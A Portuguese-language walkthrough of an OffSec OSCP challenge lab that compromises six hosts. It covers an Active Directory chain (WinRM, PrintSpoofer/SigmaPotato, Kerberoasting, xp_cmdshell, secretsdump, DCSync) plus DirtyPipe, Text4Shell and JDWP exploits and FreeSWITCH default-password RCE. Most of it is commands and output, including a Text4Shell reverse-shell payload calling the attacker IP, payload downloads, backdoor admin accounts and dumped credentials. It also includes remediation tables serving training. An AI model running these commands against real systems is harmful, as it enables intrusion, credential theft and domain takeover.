---
tags: [pentest, oscp, writeup, offsec, active-directory, independent-challenges]
alvo: "192.168.131.147 / 149 / 150 / 151 / 10.10.131.146 / 148"
hostname: "MS01 / MS02 / DC01 / Kiero / Berlin / Gust"
plataforma: "OffSec"
servico: "WinRM, MSSQL, AD, SNMP, Tomcat, FreeSWITCH"
cve: "CVE-2022-42889, CVE-2022-0847"
nivel: "Medium / Hard"
status: "rooted"
data: "2026-09-30"
atacante_ip: "192.168.45.167"
---

# Walkthrough — OSCP Challenge Lab B

> **📁 Artefatos:** ver pasta [`www/`](www/) — `PrintSpoofer64.exe`, `SigmaPotato.exe`, `nc64.exe`, `dirtypipe`, `jdwp3.py`, `fs_exec.py`

---

## Índice

- [Visão geral da cadeia](#visão-geral-da-cadeia)
- [Como pensar neste lab](#como-pensar-neste-lab)
- [Conceitos para iniciante total](#conceitos-para-iniciante-total)
- [Pré-requisitos](#pré-requisitos)
- [MS01 — Entry Point AD (192.168.131.147)](#ms01--entry-point-ad-192168131147)
- [MS02 — SQL Server (10.10.131.148)](#ms02--sql-server-1010131148)
- [DC01 — Domain Controller (10.10.131.146)](#dc01--domain-controller-1010131146)
- [Kiero — Linux Challenge (192.168.131.149)](#kiero--linux-challenge-192168131149)
- [Berlin — Java App Challenge (192.168.131.150)](#berlin--java-app-challenge-192168131150)
- [Gust — Windows VoIP Challenge (192.168.131.151)](#gust--windows-voip-challenge-192168131151)
- [Troubleshooting real](#troubleshooting-real)
- [Causa-raiz e correção](#causa-raiz-e-correção)
- [Glossário](#glossário)
- [Checklist final](#checklist-final)
- [Cadeia de exploração resumida](#cadeia-de-exploração-resumida)

---

## Visão geral da cadeia

```
RECONHECIMENTO EXTERNO (192.168.131.0/24)
│
├─ MS01 (192.168.131.147) — WinRM com creds Eric.Wallows
│    └─ SeImpersonatePrivilege → PrintSpoofer → admin local
│         └─ SSH SOCKS5 pivot → 10.10.131.0/24
│              │
│              ├─ MS02 (10.10.131.148) — Kerberoasting sql_svc:Dolphin1
│              │    └─ MSSQL xp_cmdshell → SeImpersonate → SigmaPotato → SYSTEM
│              │         └─ secretsdump LSA → 7Tg9M9MZbzAokR9
│              │              └─ DC01 (10.10.131.146) — wmiexec → proof.txt
│              │                   └─ DCSync → todos os hashes do domínio
│              │
├─ Kiero (192.168.131.149) — SNMP public → FTP → SSH key → DirtyPipe → root
│
├─ Berlin (192.168.131.150) — Text4Shell → SSH dev → JDWP root
│
└─ Gust (192.168.131.151) — FreeSWITCH ClueCon → SigmaPotato → SYSTEM
```

**Resumo executivo:** O lab Bravo combina um AD set de três máquinas (MS01→MS02→DC01) com três desafios independentes. O AD é comprometido por cadeia linear: credenciais fornecidas → SeImpersonate → Kerberoasting → MSSQL → segredos LSA → DC. Os independentes exploram CVEs específicos (Text4Shell, DirtyPipe) e serviços mal configurados (SNMP padrão, FreeSWITCH senha padrão) com escalação via SeImpersonatePrivilege (SigmaPotato) ou vulnerabilidade de kernel (DirtyPipe).

---

## Como pensar neste lab

- **Observação inicial:** cinco hosts com IP direto (192.168.131.x) + dois internos (10.10.131.x); MS01 é dual-homed — ponto de pivot óbvio
- **Restrição:** rede interna 10.10.131.0/24 inacessível sem pivot; firewall outbound bloqueia reverse shells em alguns hosts (Gust, MS02)
- **Pergunta ofensiva:** "Qual host dá acesso à rede interna mais rápido?"
- **Hipótese:** MS01 com WinRM aberto e creds fornecidas → SSH tunneling como pivot mais simples
- **Decisão de sequência:** AD primeiro (MS01→MS02→DC01) enquanto proxy está ativo; independentes em paralelo ou depois
- **Lição aprendida:** quando reverse shell não volta (firewall outbound), executar tudo via protocolo de entrada (WinRM, FreeSWITCH API) e exfiltrar dados via `certutil` ou arquivos temporários

---

## Conceitos para iniciante total

### SeImpersonatePrivilege e família Potato

- **O que é:** privilégio Windows concedido por padrão a contas de serviço (IIS, MSSQL, FreeSWITCH) que permite ao processo se passar por outro usuário após autenticação via Named Pipe
- **Por que o bug existe:** o serviço precisa autenticar usuários em nome do sistema; o abuso força NT AUTHORITY\SYSTEM a se autenticar num pipe controlado pelo atacante
- **Efeito prático:** qualquer conta de serviço com esse privilégio pode criar processos como SYSTEM
- **PrintSpoofer vs SigmaPotato:** PrintSpoofer usa Print Spooler; SigmaPotato usa servidor COM falso — ambos chegam ao mesmo resultado, mas SigmaPotato evade assinaturas de Defender que bloqueiam PrintSpoofer

### Kerberoasting

- **O que é:** ataque que solicita TGS (Ticket Granting Service) para contas com SPN registrado e tenta quebrar o hash RC4/AES offline
- **Por que o bug existe:** qualquer usuário autenticado no domínio pode solicitar TGS para contas de serviço — é comportamento protocolar normal. O hash usa a senha da conta como chave de criptografia
- **Efeito prático:** senha fraca da conta de serviço → hash quebrado sem alertar o alvo
- **Analogia:** pedir ao porteiro uma cópia encriptada da chave de qualquer sala do prédio; se o cofre for fraco, você abre offline

### LSA Secrets e AutoLogon

- **O que é:** a LSA (Local Security Authority) armazena segredos no registro — senhas de serviços e, quando AutoLogon está configurado, a senha do usuário de login automático
- **Por que o bug existe:** AutoLogon armazena a senha em `HKLM\SECURITY\Policy\Secrets` — acessível a qualquer processo SYSTEM
- **Efeito prático:** administrador que configurou AutoLogon com conta de domínio no MS02 expôs a senha do Administrator do domínio

### CVE-2022-42889 (Text4Shell)

- **O que é:** RCE na biblioteca Apache Commons Text ≤ 1.9; interpolação de strings com `${script:javascript:...}` executa código via motor Nashorn do JDK
- **Por que o bug existe:** `StringSubstitutor.replace()` processa interpoladores perigosos sem sanitizar entrada do usuário
- **Efeito prático:** parâmetro GET/POST que passa pelo StringSubstitutor executa qualquer comando do OS
- **Analogia:** campo de busca que executa o que você digitar como código de programação

### CVE-2022-0847 (DirtyPipe)

- **O que é:** vulnerabilidade kernel Linux ≥ 5.8 que permite sobrescrever conteúdo de arquivos read-only via `splice()` + `write()` no subsistema de pipes
- **Por que o bug existe:** flag `PIPE_BUF_FLAG_CAN_MERGE` não era inicializada corretamente, causando vazamento de dados do pipe para cache de arquivos adjacentes
- **Efeito prático:** qualquer usuário pode sobrescrever `/etc/passwd`, injetar em SUID binários — escalação imediata para root sem senha

### JDWP (Java Debug Wire Protocol)

- **O que é:** protocolo de debug remoto da JVM; quando ativo, permite a um debugger externo executar código arbitrário no processo JVM via TCP
- **Por que o bug existe:** processo foi iniciado em produção com `-Xdebug -Xrunjdwp:transport=dt_socket,address=8000,server=y` sem restrição de IP
- **Efeito prático:** acesso TCP à porta 8000 = execução de código no contexto do processo — aqui, root

### FreeSWITCH Event Socket (ClueCon)

- **O que é:** interface TCP de controle do FreeSWITCH na porta 8021; autenticação por senha simples; `api system <cmd>` executa comandos do OS
- **Por que o bug existe:** senha padrão `ClueCon` não foi alterada após instalação; porta exposta externamente
- **Efeito prático:** RCE como o usuário que executa o serviço FreeSWITCH

---

## Pré-requisitos

| Item | Valor |
|---|---|
| IP atacante (tun0) | `192.168.45.167` |
| MS01 | `192.168.131.147` — Eric.Wallows:EricLikesRunning800 |
| MS02 | `10.10.131.148` — interno, via proxy |
| DC01 | `10.10.131.146` — interno, via proxy |
| Kiero | `192.168.131.149` |
| Berlin | `192.168.131.150` |
| Gust | `192.168.131.151` |
| Servidor HTTP | `python3 -m http.server 8080 -d www/` |
| Proxy SOCKS | `ssh -D 1080 Eric.Wallows@192.168.131.147` |
| Proxychains | `/tmp/proxychains_bravo.conf` → `socks5 127.0.0.1 1080` |
| Ferramentas | `nmap, evil-winrm, nxc, impacket-*, john, hydra, snmpwalk, gobuster, faketime, proxychains4` |
| Binários | `PrintSpoofer64.exe, SigmaPotato.exe, nc64.exe, dirtypipe, jdwp3.py, fs_exec.py` |

> ⚠️ **Clock skew Kerberos:** antes de qualquer ataque Kerberos, sincronizar o relógio com o DC usando `faketime`. Não usar `sudo date -s` durante VPN ativa — derruba a sessão OpenVPN.

---

## MS01 — Entry Point AD (192.168.131.147)

### Fase 1 — Reconhecimento

```bash
nmap -p- --open -T5 --min-rate=5000 -Pn -n 192.168.131.147
```

```
21/tcp    open  ftp
22/tcp    open  ssh
135/tcp   open  msrpc
139/tcp   open  netbios-ssn
445/tcp   open  microsoft-ds
5985/tcp  open  wsman          ← WinRM
47001/tcp open  winrm
```

**Verificar credenciais:**

```bash
nxc winrm 192.168.131.147 -u 'Eric.Wallows' -p 'EricLikesRunning800'
# → [+] oscp.exam\Eric.Wallows:EricLikesRunning800 (Pwn3d!)
```

### Fase 2 — Foothold e escalação

```bash
evil-winrm -i 192.168.131.147 -u 'Eric.Wallows' -p 'EricLikesRunning800'
```

```powershell
whoami /priv
# SeImpersonatePrivilege   Enabled  ← vetor de escalação
ipconfig /all
# 192.168.131.147 + 10.10.131.147  ← dual-homed
```

**Transferir PrintSpoofer:**

```bash
# Kali: python3 -m http.server 8080 -d www/
# No shell WinRM:
certutil -urlcache -split -f http://192.168.45.167:8080/PrintSpoofer64.exe C:\Windows\Tasks\PrintSpoofer64.exe
```

**Adicionar Eric.Wallows aos admins locais via PrintSpoofer:**

```bash
nxc winrm 192.168.131.147 -u 'Eric.Wallows' -p 'EricLikesRunning800' -x \
  'C:\Windows\Tasks\PrintSpoofer64.exe -c "cmd /c net localgroup administrators eric.wallows /add"'
```

**Dump SAM:**

```bash
nxc smb 192.168.131.147 -u 'Eric.Wallows' -p 'EricLikesRunning800' --sam
```

```
Administrator:500:...:3c4495bbd678fac8c9d218be4f2bbc7b:::  → December31
support:1003:...:d9358122015c5b159574a88b3c0d2071:::        → Freedom1
```

### Fase 3 — Pivot SOCKS5

```bash
sshpass -p 'EricLikesRunning800' ssh \
  -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null \
  -D 1080 -N -f Eric.Wallows@192.168.131.147

cat > /tmp/proxychains_bravo.conf << 'EOF'
strict_chain
proxy_dns
[ProxyList]
socks5 127.0.0.1 1080
EOF

proxychains4 -f /tmp/proxychains_bravo.conf nc -w 3 -z 10.10.131.148 1433
# → 10.10.131.148:1433 open  ✓
```

> **Nota:** MS01 não possui `local.txt`/`proof.txt` no Desktop — bug de geração do lab confirmado.

---

## MS02 — SQL Server (10.10.131.148)

### Fase 1 — Kerberoasting

**Sincronizar relógio antes do ataque:**

```bash
faketime "$(date -u -d "$(python3 -c "
import socket,struct,datetime
s=socket.socket(socket.AF_INET,socket.SOCK_DGRAM)
s.settimeout(3)
s.sendto(b'\x1b'+47*b'\0',('10.10.131.146',123))
d=s.recv(1024)
t=struct.unpack('!12I',d)[10]-2208988800
print(datetime.datetime.utcfromtimestamp(t).strftime('%Y-%m-%d %H:%M:%S'))
")" +"%Y-%m-%d %H:%M:%S")" \
  impacket-GetUserSPNs \
  -request -dc-ip 10.10.131.146 \
  oscp.exam/eric.wallows:EricLikesRunning800 \
  -outputfile /tmp/spn_hashes_bravo.txt
```

**SPNs encontrados:**

```
MSSQL/MS02.oscp.exam  sql_svc
HTTP/MS01.oscp.exam   web_svc
```

**Cracking:**

```bash
john /tmp/spn_hashes_bravo.txt --wordlist=/usr/share/wordlists/rockyou.txt --format=krb5tgs
```

| Conta | Senha |
|-------|-------|
| sql_svc | `Dolphin1` |
| web_svc | `Diamond1` |

### Fase 2 — MSSQL → SYSTEM

```bash
proxychains4 -f /tmp/proxychains_bravo.conf \
  impacket-mssqlclient oscp.exam/sql_svc:Dolphin1@10.10.131.148 -windows-auth
```

```sql
EXEC sp_configure 'show advanced options', 1; RECONFIGURE;
EXEC sp_configure 'xp_cmdshell', 1; RECONFIGURE;
EXEC xp_cmdshell 'whoami /priv';
-- SeImpersonatePrivilege  Enabled
```

**Copiar SigmaPotato do share MS01:**

```sql
EXEC xp_cmdshell 'net use \\10.10.131.147\c$ /user:oscp.exam\eric.wallows EricLikesRunning800';
EXEC xp_cmdshell 'copy \\10.10.131.147\c$\Windows\Tasks\SigmaPotato.exe C:\ProgramData\sp.exe';
```

**Criar usuário admin via SigmaPotato:**

```sql
EXEC xp_cmdshell 'C:\ProgramData\sp.exe "cmd /c net user hacker Hacker123! /add"';
EXEC xp_cmdshell 'C:\ProgramData\sp.exe "cmd /c net localgroup administrators hacker /add"';
EXEC xp_cmdshell 'C:\ProgramData\sp.exe "cmd /c net localgroup ""Remote Management Users"" hacker /add"';
EXEC xp_cmdshell 'C:\ProgramData\sp.exe "reg add HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System /v LocalAccountTokenFilterPolicy /t REG_DWORD /d 1 /f"';
```

### Fase 3 — Secretsdump → credencial de domínio

```bash
proxychains4 -f /tmp/proxychains_bravo.conf \
  impacket-secretsdump hacker:Hacker123!@10.10.131.148
```

```
[*] DefaultPassword
OSCP.exam\Administrator:7Tg9M9MZbzAokR9   ← SENHA DO DOMAIN ADMIN
```

> **Nota:** MS02 não possui `local.txt`/`proof.txt` — bug de geração do lab confirmado.

---

## DC01 — Domain Controller (10.10.131.146)

### Acesso direto com senha obtida

```bash
proxychains4 -f /tmp/proxychains_bravo.conf \
  impacket-wmiexec 'oscp.exam/Administrator:7Tg9M9MZbzAokR9@10.10.131.146'
```

```
C:\> type C:\Users\Administrator\Desktop\proof.txt
```

**Flag proof.txt:**

```
30e3e759ed4b3aee5f8f0e08c445c710
```

### DCSync — comprometimento total do domínio

```bash
proxychains4 -f /tmp/proxychains_bravo.conf \
  impacket-secretsdump 'oscp.exam/Administrator:7Tg9M9MZbzAokR9@10.10.131.146'
```

```
Administrator:500:...:59b280ba707d22e3ef0aa587fc29ffe5:::
krbtgt:502:...:b99a7f3abc...:::   ← Golden Ticket possível
```

---

## Kiero — Linux Challenge (192.168.131.149)

### Fase 1 — Reconhecimento

```bash
nmap -p- --open -T5 --min-rate=5000 -Pn -n 192.168.131.149
nmap -sU -p161 --open -Pn -n 192.168.131.149
```

```
21/tcp  open  ftp (vsftpd 3.0.3)
22/tcp  open  ssh (OpenSSH 8.2p1)
80/tcp  open  http (Apache 2.4.41)
161/udp open  snmp
```

### Fase 2 — Enumeração SNMP

```bash
hydra -P /usr/share/wordlists/seclists/Discovery/SNMP/common-snmp-community-strings.txt \
  snmp://192.168.131.149
# → password: public
```

```bash
snmpwalk -v2c -c public 192.168.131.149 NET-SNMP-EXTEND-MIB::nsExtendObjects
```

```
nsExtendCommand."RESET_PASSWD" = STRING: /home/john/RESET_PASSWD
nsExtendOutput1Line."RESET_PASSWD" = STRING: Resetting kiero password to default
```

**Kernel via SNMP:**

```bash
snmpwalk -v2c -c public 192.168.131.149 .1.3.6.1.2.1.1.1.0
# Linux oscp 5.9.0-050900-generic  ← DirtyPipe!
```

### Fase 3 — FTP → SSH

```bash
ftp 192.168.131.149   # kiero:kiero
# get id_rsa /tmp/kiero_id_rsa
chmod 600 /tmp/kiero_id_rsa
ssh john@192.168.131.149 -i /tmp/kiero_id_rsa
```

**Flag local.txt:**

```bash
cat /home/john/local.txt
# dedffbe7d68a91049855ed6efad98b10
```

### Fase 4 — DirtyPipe (CVE-2022-0847)

```bash
wget http://192.168.45.167:8080/dirtypipe -O /tmp/dirtypipe
chmod +x /tmp/dirtypipe
/tmp/dirtypipe /usr/bin/su
# → Done! Run /tmp/sh -p to get root shell.
```

**Flag proof.txt:**

```bash
echo 'cat /root/proof.txt' | /tmp/sh -p
# 2857c164f154a534a27b31db6d475152
```

---

## Berlin — Java App Challenge (192.168.131.150)

### Fase 1 — Reconhecimento e enumeração web

```bash
nmap -p- --open -T5 --min-rate=5000 -Pn -n 192.168.131.150
# 22/tcp open ssh; 8080/tcp open http (Tomcat)

gobuster dir -u http://192.168.131.150:8080 \
  -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt -t 100
# /search  /CHANGELOG  ← CRÍTICO
```

```bash
curl -s http://192.168.131.150:8080/CHANGELOG
# Version 0.2: Added Apache Commons Text 1.8  ← Text4Shell!
```

### Fase 2 — Text4Shell (CVE-2022-42889)

**Listener:**

```bash
nc -lvnp 4444
```

**Payload:**

```bash
curl -s "http://192.168.131.150:8080/search?query=%24%7Bscript%3Ajavascript%3Ajava.lang.Runtime.getRuntime%28%29.exec%28%27busybox%20nc%20192.168.45.167%204444%20-e%20sh%27%29%7D"
```

Payload decodificado:
```
${script:javascript:java.lang.Runtime.getRuntime().exec('busybox nc 192.168.45.167 4444 -e sh')}
```

```
# shell como dev
uid=1001(dev) gid=1001(dev)
```

**Flag local.txt:**

```bash
cat /home/dev/local.txt
# ca56ea8e4dc8c1621536fe286840d129
```

### Fase 3 — Injeção de chave SSH

```bash
# Kali:
ssh-keygen -t ed25519 -f /tmp/berlin_key -N ""

# Shell dev:
mkdir -p /home/dev/.ssh && chmod 700 /home/dev/.ssh
echo "$(cat /tmp/berlin_key.pub)" >> /home/dev/.ssh/authorized_keys
chmod 600 /home/dev/.ssh/authorized_keys

# Kali:
ssh -o StrictHostKeyChecking=no -i /tmp/berlin_key dev@192.168.131.150
```

### Fase 4 — JDWP root

```bash
# Identificar processo root com JDWP
ps aux | grep java
# root  699  java -Xdebug -Xrunjdwp:transport=dt_socket,address=8000,server=y /opt/stats/App.java
```

**Configurar tunnels SSH:**

```bash
# Tunnel JDWP (8000 → local 8002)
ssh -o StrictHostKeyChecking=no -i /tmp/berlin_key \
  -L 8002:127.0.0.1:8000 -N -f dev@192.168.131.150

# Tunnel trigger StatsApp (5000 → local 5001)
ssh -o StrictHostKeyChecking=no -i /tmp/berlin_key \
  -L 5001:127.0.0.1:5000 -N -f dev@192.168.131.150
```

**Exploit JDWP (script wrapper):**

```bash
cat > /tmp/run_jdwp.sh << 'EOF'
#!/bin/bash
pkill -f "jdwp3.py" 2>/dev/null; sleep 1
python3 "www/jdwp3.py" -t 127.0.0.1 -p 8002 \
  --cmd "cp /root/proof.txt /tmp/berlin_proof.txt" \
  > /tmp/jdwp_out.txt 2>&1 &
JPID=$!
sleep 4
echo "" | nc -w 3 127.0.0.1 5001 2>/dev/null   # trigger evento
sleep 5
kill $JPID 2>/dev/null; wait $JPID 2>/dev/null
EOF
bash /tmp/run_jdwp.sh
```

```
[!] exec OK!
[+] VM resumed
```

**Flag proof.txt:**

```bash
ssh -i /tmp/berlin_key dev@192.168.131.150 "cat /tmp/berlin_proof.txt"
# 4c46a8258417643a0b9343ca1e50db17
```

---

## Gust — Windows VoIP Challenge (192.168.131.151)

### Fase 1 — Reconhecimento

```bash
nmap -p- --open -T5 --min-rate=5000 -Pn -n 192.168.131.151
```

```
80/tcp   open  http (IIS 10.0)
3389/tcp open  ms-wbt-server (RDP)
5060/tcp open  sip (FreeSWITCH 1.10.1~64bit)
8021/tcp open  freeswitch-event   ← Event Socket
```

### Fase 2 — FreeSWITCH RCE

**Verificar senha padrão:**

```bash
python3 www/fs_exec.py 192.168.131.151 "whoami"
# Authenticated
# oscp\chris
```

**Verificar privilégios:**

```bash
python3 www/fs_exec.py 192.168.131.151 "whoami /priv"
# SeImpersonatePrivilege  Enabled  ← SigmaPotato
```

**Transferir binários:**

```bash
python3 www/fs_exec.py 192.168.131.151 \
  "powershell -c \"Invoke-WebRequest http://192.168.45.167:8080/SigmaPotato.exe -OutFile C:\\Windows\\Tasks\\SigmaPotato.exe\""
python3 www/fs_exec.py 192.168.131.151 \
  "powershell -c \"Invoke-WebRequest http://192.168.45.167:8080/nc64.exe -OutFile C:\\Windows\\Tasks\\nc64.exe\""
```

**Flag local.txt (via certutil — sem reverse shell):**

```bash
python3 www/fs_exec.py 192.168.131.151 \
  "certutil -encode C:\\Users\\chris\\Desktop\\local.txt C:\\Windows\\Tasks\\local_b64.txt && certutil -dump C:\\Windows\\Tasks\\local_b64.txt"
# UTF-16LE decodificado:
# d956ea9db11de2266a69a4030ec44cef
```

### Fase 3 — SigmaPotato → SYSTEM → proof.txt

```bash
# Copiar proof.txt como SYSTEM
python3 www/fs_exec.py 192.168.131.151 \
  "C:\\Windows\\Tasks\\SigmaPotato.exe \"cmd /c type C:\\Users\\Administrator\\Desktop\\proof.txt > C:\\Windows\\Tasks\\gust_proof.txt 2>&1\""

# Dar permissão de leitura
python3 www/fs_exec.py 192.168.131.151 \
  "C:\\Windows\\Tasks\\SigmaPotato.exe \"cmd /c icacls C:\\Windows\\Tasks\\gust_proof.txt /grant Everyone:F\""

# Ler via certutil
python3 www/fs_exec.py 192.168.131.151 \
  "certutil -encode C:\\Windows\\Tasks\\gust_proof.txt C:\\Windows\\Tasks\\gust_b64.txt && certutil -dump C:\\Windows\\Tasks\\gust_b64.txt"
```

```
0000  36 66 31 33 37 30 61 34  37 33 30 32 38 65 39 66   6f1370a473028e9f
0010  32 31 66 31 32 66 62 34  31 66 65 30 62 63 35 34   21f12fb41fe0bc54
```

**Flag proof.txt:**

```
6f1370a473028e9f21f12fb41fe0bc54
```

---

## Troubleshooting real

| Sintoma | Host | Causa | Solução |
|---|---|---|---|
| `KRB_AP_ERR_SKEW` no GetUserSPNs | MS02 | Clock skew Kali ↔ DC > 5 min | `faketime` com horário NTP do DC; nunca `sudo date -s` com VPN ativa |
| Proxy SOCKS caiu | MS01 | Processo SSH em background morreu | Reconectar: `sshpass -p '...' ssh -D 1080 -N -f Eric.Wallows@...` |
| PrintSpoofer bloqueado pelo Defender | MS02 | Assinatura do Defender | Usar SigmaPotato — não detectado |
| `net use` para MS01 falhou | MS02 | MS02 usa IP interno; MS01 externo 192.168.131.147 não roteável a partir de 10.x | Usar IP interno de MS01: `10.10.131.147` |
| Reverse shell não voltou (nc64) | Gust, MS02 | Firewall outbound bloqueando | Usar protocolo de entrada (FreeSWITCH API, WinRM) + exfiltração via certutil |
| JDWP esperando evento indefinidamente | Berlin | App.java só dispara println() ao receber conexão na porta 5000 | Tunnel SSH 5001→5000; `echo "" \| nc -w 3 127.0.0.1 5001` para trigger |
| `certutil -encode` retorna Access Denied | Gust | Arquivo escrito por SYSTEM; chris não tem leitura | SigmaPotato → `icacls ... /grant Everyone:F` antes de ler |
| Text4Shell: sem output | Berlin | `Runtime.exec()` retorna `Process`, não saída | Usar reverse shell (busybox nc) ou injetar chave SSH |
| FTP anônimo TIMEOUT | Kiero | Modo passivo bloqueado por firewall | `ftp -A` (modo ativo) |
| SSH `UNPROTECTED PRIVATE KEY FILE` | Kiero, Berlin | Permissões erradas na chave | `chmod 600 /tmp/kiero_id_rsa` |

---

## Causa-raiz e correção

| Vulnerabilidade | Host | Causa-raiz | Correção |
|---|---|---|---|
| Credenciais WinRM expostas | MS01 | Senha de domínio simples sem MFA | Política de senhas fortes + MFA para acesso remoto |
| SeImpersonatePrivilege em usuários comuns | MS01, MS02, Gust | Contas com privilégios excessivos por herança de grupo | Princípio do menor privilégio; remover SeImpersonatePrivilege de contas não-serviço |
| Kerberoasting (sql_svc:Dolphin1) | MS02 | Conta de serviço com senha fraca e SPN | Usar gMSA (Group Managed Service Accounts) com rotação automática |
| LSA AutoLogon com DA credentials | MS02→DC01 | Admin configurou AutoLogon com conta de domínio | Nunca usar credenciais de domínio em AutoLogon; usar LAPS |
| SNMP community string padrão | Kiero | Community string `public` não alterada | Usar SNMPv3 com autenticação; alterar community string |
| Chave SSH privada em servidor FTP | Kiero | Credenciais armazenadas em local compartilhado | Nunca armazenar chaves privadas em servidores acessíveis |
| CVE-2022-0847 DirtyPipe | Kiero | Kernel 5.9.0 sem patch | Atualizar kernel; usar distribuições com backport de segurança |
| CVE-2022-42889 Text4Shell | Berlin | Commons Text 1.8 sem atualização | Atualizar para ≥ 1.10; desabilitar interpoladores `script`, `dns`, `url` |
| JDWP ativo em produção como root | Berlin | Flags de debug não removidas do processo de produção | Remover `-Xdebug` em produção; restringir a `127.0.0.1` se necessário |
| FreeSWITCH senha padrão ClueCon | Gust | Senha não alterada após instalação | Alterar senha em `event_socket.conf.xml`; não expor 8021 externamente |

---

## Glossário

- **WinRM** — Windows Remote Management; shell remoto Windows via HTTP/HTTPS (5985/5986)
- **SeImpersonatePrivilege** — privilégio Windows que permite impersonar outro usuário via Named Pipe; abusável por contas de serviço
- **PrintSpoofer** — exploit que força SYSTEM a se autenticar num Named Pipe controlado via Print Spooler
- **SigmaPotato** — variante Potato que usa servidor COM falso; eleva para SYSTEM sem acionar Defender
- **Kerberoasting** — solicita TGS para contas com SPN e quebra hash RC4 offline
- **TGS** — Ticket Granting Service; ticket Kerberos para acesso a serviço específico
- **SPN** — Service Principal Name; identificador de serviço no AD; contas com SPN são vulneráveis a Kerberoasting
- **xp_cmdshell** — procedure SQL Server que executa comandos OS; desabilitada por padrão
- **LSA Secrets** — área protegida do registro Windows com senhas de serviços e AutoLogon
- **AutoLogon** — configuração de login automático; armazena senha no registro
- **DCSync** — técnica que replica hashes do AD fingindo ser DC secundário; não precisa de código no alvo
- **Golden Ticket** — ticket Kerberos forjado com hash do krbtgt; acesso permanente ao domínio
- **SOCKS5 proxy** — túnel TCP/UDP através de host intermediário; habilita acesso a redes isoladas
- **SNMP** — Simple Network Management Protocol; UDP para monitoramento; v1/v2c usa community string como senha
- **NET-SNMP-EXTEND** — extensão que executa scripts via SNMP e expõe saída
- **DirtyPipe (CVE-2022-0847)** — bug kernel Linux ≥ 5.8 que permite sobrescrever arquivos read-only
- **Text4Shell (CVE-2022-42889)** — RCE via Apache Commons Text ≤ 1.9; prefixo `${script:javascript:...}` executa código
- **StringSubstitutor** — classe Java do Commons Text para interpolação de strings; vulnerável com entrada não sanitizada
- **JDWP** — Java Debug Wire Protocol; permite execução de código remoto em processos JVM via TCP
- **FreeSWITCH Event Socket** — interface TCP de controle do FreeSWITCH; `api system` executa comandos OS
- **ClueCon** — senha padrão do FreeSWITCH Event Socket
- **certutil** — utilitário Windows para certificados; abusável para encode/decode de arquivos e download de binários
- **PTH (Pass-the-Hash)** — autenticação com hash NTLM diretamente, sem saber a senha
- **SSH -L (local forward)** — redireciona porta local para porta remota via túnel SSH
- **SSH -D (SOCKS proxy)** — cria proxy SOCKS5 local que tunela tráfego via host SSH

---

## Checklist final

- [x] Nmap completo `-p-` antes do scan detalhado em todos os hosts
- [x] SNMP UDP (`-sU -p161`) verificado em hosts Linux
- [x] Credenciais fornecidas testadas em WinRM antes de qualquer exploit
- [x] Proxy SOCKS5 configurado antes de tentar acessar rede interna
- [x] Clock sync com DC antes de qualquer ataque Kerberos
- [x] `whoami /priv` verificado imediatamente após shell Windows
- [x] `id && uname -a` verificados imediatamente após shell Linux
- [x] `sudo -l` + `find / -perm -4000` verificados em hosts Linux
- [x] Flags localizadas via `find` / `dir /s`; conteúdo lido e anotado
- [x] Artefatos criados salvos em `www/`
- [x] Reconectar proxy SOCKS se conexões internas pararem de funcionar

---

## Cadeia de exploração resumida

```
RECONHECIMENTO INICIAL
nmap 192.168.131.0/24 → 6 hosts identificados

MS01 (192.168.131.147)
  nxc winrm → Pwn3d! (Eric.Wallows:EricLikesRunning800)
  → evil-winrm → SeImpersonatePrivilege
  → PrintSpoofer → admin local → SAM dump → December31, Freedom1
  → ssh -D 1080 → SOCKS5 proxy → 10.10.131.0/24 acessível

MS02 (10.10.131.148) — via proxy
  faketime + impacket-GetUserSPNs → sql_svc:Dolphin1, web_svc:Diamond1
  → impacket-mssqlclient → xp_cmdshell → SeImpersonatePrivilege
  → SigmaPotato → hacker:Hacker123! admin local
  → impacket-secretsdump → LSA DefaultPassword: 7Tg9M9MZbzAokR9

DC01 (10.10.131.146) — via proxy
  impacket-wmiexec → proof.txt → 30e3e759ed4b3aee5f8f0e08c445c710
  impacket-secretsdump DCSync → hash krbtgt → domínio totalmente comprometido ✓

Kiero (192.168.131.149)
  hydra snmp → "public" → snmpwalk → RESET_PASSWD + kernel 5.9.0
  → ftp kiero:kiero → get id_rsa → ssh john@...
  → local.txt → dedffbe7d68a91049855ed6efad98b10
  → wget dirtypipe → ./dirtypipe /usr/bin/su
  → proof.txt → 2857c164f154a534a27b31db6d475152 ✓

Berlin (192.168.131.150)
  gobuster → /CHANGELOG → Commons Text 1.8
  → CVE-2022-42889 → /search?query=${script:...} → shell dev
  → local.txt → ca56ea8e4dc8c1621536fe286840d129
  → injetar ssh key → ssh dev@... → ps aux → JDWP root (porta 8000)
  → ssh -L 8002:127.0.0.1:8000 + ssh -L 5001:127.0.0.1:5000
  → jdwp3.py --cmd "cp /root/proof.txt /tmp/..." + nc trigger
  → proof.txt → 4c46a8258417643a0b9343ca1e50db17 ✓

Gust (192.168.131.151)
  nmap → FreeSWITCH 8021 → fs_exec.py → "auth ClueCon" → whoami: chris
  → SeImpersonatePrivilege → Invoke-WebRequest → SigmaPotato.exe
  → certutil → local.txt → d956ea9db11de2266a69a4030ec44cef
  → SigmaPotato "type proof.txt" → icacls Everyone:F → certutil dump
  → proof.txt → 6f1370a473028e9f21f12fb41fe0bc54 ✓

TODOS OS 6 HOSTS COMPROMETIDOS ✓
```
